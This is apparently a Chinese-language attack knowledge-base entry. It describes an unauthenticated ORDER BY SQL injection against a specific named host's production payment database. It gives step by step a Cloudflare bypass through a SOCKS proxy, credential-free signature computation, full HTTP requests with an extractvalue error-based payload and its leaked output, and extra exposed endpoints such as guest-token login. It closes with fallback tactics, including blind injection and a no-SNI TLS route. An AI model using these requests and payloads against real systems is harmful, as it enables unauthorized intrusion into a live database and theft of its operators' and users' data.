# acc-sgh5gx1ayg.iw7.io — cc-account-api 未授权 ORDER BY 注入（CF 前置 /api 前缀形态）

> 技术同源：通用模式 KB 590；同库（p1_*）实例 acc.iw7acc.com KB 693；另一 CF+/api 形态实例 KB 691。
> 本条目只记录本 Host 独有的事实：部署形态、签名口径、同库证据、旁证接口。

## 0. 部署形态（决定 URL 怎么写）
- 入口：https://acc-sgh5gx1ayg.iw7.io
- 前置：Cloudflare（响应头 Server: cloudflare、CF-RAY: ...-NRT、cf-cache-status: DYNAMIC）
- 源站：独立 nginx，**只反代 /api 前缀**；GET / → 404 / 548B nginx 默认页
- 源站路径泄露：/www/wwwroot/cc-account-api-test（由 /api/index/index 返回的 README 得到）
- 与 13.232.204.100 ALB 虚站无关：该 Host 在 ALB 上返回 404/0B

## 1. 出口问题（第一步就要解决）
本机默认出口：403 / 17B  `error code: 1006`（Cloudflare ASN 拦截）
可用出口：socks5h://127.0.0.1:10808  → 出口 207.148.98.54

```bash
curl.exe -s -x socks5h://127.0.0.1:10808 \
  https://acc-sgh5gx1ayg.iw7.io/ -o /dev/null -D -
# 期望：HTTP/1.1 404，Server: cloudflare，CF-RAY 存在
```

## 2. 签名口径（零凭据可算）
- query  `sign = md5("")`                         = d41d8cd98f00b204e9800998ecf8427e
- body   `sign = md5(f"{ms},{uid},{search}")`     = AUTO,64099670,0 → 97b124c04a83cfde5404e85c185bafdc
- **sort 不在签名覆盖范围内**，改 sort 不需要重算 sign

## 3. 基线（200 / 53B）

```
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc-sgh5gx1ayg.iw7.io
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```
响应：
```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

## 4. 判注入（sort=desc'）

```
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc-sgh5gx1ayg.iw7.io
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%27&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```
响应：HTTP/1.1 500 / 7634B
```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
near '' limit 10 offset 0 ...
in /cc-account-api/vendor/illuminate/database/Connection.php:423
```

## 5. 报错回读（extractvalue，只读）

把 body 的 sort 换成（URL 编码后）：

```
desc,extractvalue(1,concat(0x7e,substr((select database()),1,31)))
```

响应：HTTP/1.1 500
```
General error: 1105 XPATH syntax error: '~p1_cc-pay-center'
```

同法结果：
| 目标 | 回显 |
|---|---|
| version() | ~8.0.44 |
| database() | ~p1_cc-pay-center |
| performance_schema.global_variables('hostname') | ~ip-172-30-0-250 |
| information_schema.schemata 计数 | ~10 |

结论：与 acc.iw7acc.com 命中**同一套 p1_* 生产库**（同 RDS ip-172-30-0-250），这是同 RDS 上第三个可用未授权入口。

## 6. 同 Host 旁证
```bash
# 部署 README（零凭据）
POST /api/index/index?sign=d41d8cd98f00b204e9800998ecf8427e
# → 200 / 3192B，暴露 /www/wwwroot/cc-account-api-test

# 控制器绝对路径 + 行号
POST /api/index/test?sign=d41d8cd98f00b204e9800998ecf8427e
# → 500 / 2305B，TypeError ... IndexController.php:27

# 无密钥游客 token
POST /api/login/loginGuest
# body: device_id=1&token=1&sign=md5("device_id=1&token=1")
# → 200 / 602B，游客 token（uid=46135213，同租户 p1/sys7）
```

## 7. 证伪 / 失败原因
- `sort=desc'` 返回 200 正常 list → debug 关闭或已修复，改布尔/时间盲注
- extractvalue 无 XPATH 回显 → 报错通道被关，同上
- database() 不是 p1_cc-pay-center → 结论不成立（可能打到别的租户库）
- 403/17B error code:1006 → 出口被 CF 拦
- 404/0B → 该 Host 落到 ALB 虚站，改用 KB 693/700 的裸 TLS 不发 SNI 通道

## 8. 边界
仅只读 SELECT / extractvalue；未做写、DDL、DML、INTO OUTFILE；未投业务数据。